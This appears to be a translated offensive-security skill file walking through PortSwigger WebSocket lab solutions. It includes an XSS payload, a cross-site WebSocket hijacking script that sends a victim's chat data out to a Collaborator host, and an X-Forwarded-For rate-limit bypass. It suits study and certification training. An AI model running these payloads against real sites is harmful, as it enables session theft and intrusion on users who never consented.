---
name: WebSockets — Deep Dive
title: WebSockets —— 深度剖析
description: 完整的 PortSwigger 深度剖析，包含针对每一种实验变体的精确 Payload，并涵盖零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/websockets/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# WebSockets —— 深度剖析

> **深度剖析实验手册** —— 覆盖每一种 PortSwigger 实验变体，包含精确 Payload、
> 绕过技术与零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实环境漏洞赏金狩猎
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准实验 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞组合。

## 实验手册

### 实验 1：操纵消息 🟢 学徒
```json
{"message":"<img src=1 onerror='alert(1)'>"}
```
通过 WebSocket 消息发送 XSS Payload。
---

### 实验 2：跨站劫持 🟡 从业者
```html
<script>var ws=new WebSocket('wss://TARGET/chat');
ws.onopen=function(){ws.send('READY');};
ws.onmessage=function(e){fetch('https://COLLAB/?'+btoa(e.data));};</script>
```
无 Origin 检查 → 从受害者的会话中窃取聊天记录。
---

### 实验 3：操纵握手 🟡 从业者
```http
X-Forwarded-For: 1.1.1.1
```
绕过 WebSocket 握手上基于 IP 的速率限制，然后发送 XSS Payload。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入校验与参数化查询。
- 创建覆盖通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方法
4. 与其他漏洞组合以升级影响
5. 尝试编码变体：URL、双重 URL、unicode、hex


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础的字符串匹配型 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[绕过原理说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入校验：** 清洗并严格对所有输入进行类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger 实验](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/websockets/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
